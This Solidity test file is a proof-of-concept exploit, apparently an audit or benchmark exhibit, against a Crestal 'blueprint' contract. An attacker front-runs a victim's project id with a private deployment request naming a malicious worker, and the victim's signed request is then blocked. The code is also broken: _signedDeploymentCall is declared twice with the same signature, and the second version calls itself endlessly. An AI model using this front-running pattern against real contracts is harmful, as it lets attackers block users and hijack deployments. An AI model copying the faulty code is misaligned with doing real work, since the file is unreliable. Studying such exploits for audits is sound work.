// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_447_L08_r1 is ExhibitHarness {
    function _signedDeploymentCall(bytes32 pid, string memory proposal, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
            pid,
            proposal,
            url,
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        address maliciousWorker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        bytes32 pidBefore = keccak256("victim-project-before");
        bytes memory dataBefore = _signedDeploymentCall(pidBefore, proposal, url);
        vm.prank(victim);
        bool okBefore = _probe("signedDeploymentRequest", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate signed request should succeed before attack");

        bytes32 pidAfter = keccak256("victim-project-after");
        vm.prank(attacker);
        bytes32 req = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pidAfter, proposal, maliciousWorker, url
        );
        assertTrue(req != bytes32(0), "attacker private request should succeed");

        bytes memory dataAfter = _signedDeploymentCall(pidAfter, proposal, url);
        vm.prank(victim);
        bool okAfter = _probe("signedDeploymentRequest", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim signed request should be blocked after attacker poisons projectId");
    }

    function _signedDeploymentCall(bytes32 pid, string memory proposal, string memory url)
        internal
        view
        returns (bytes memory)
    {
        return _signedDeploymentCall(pid, proposal, url);
    }
}
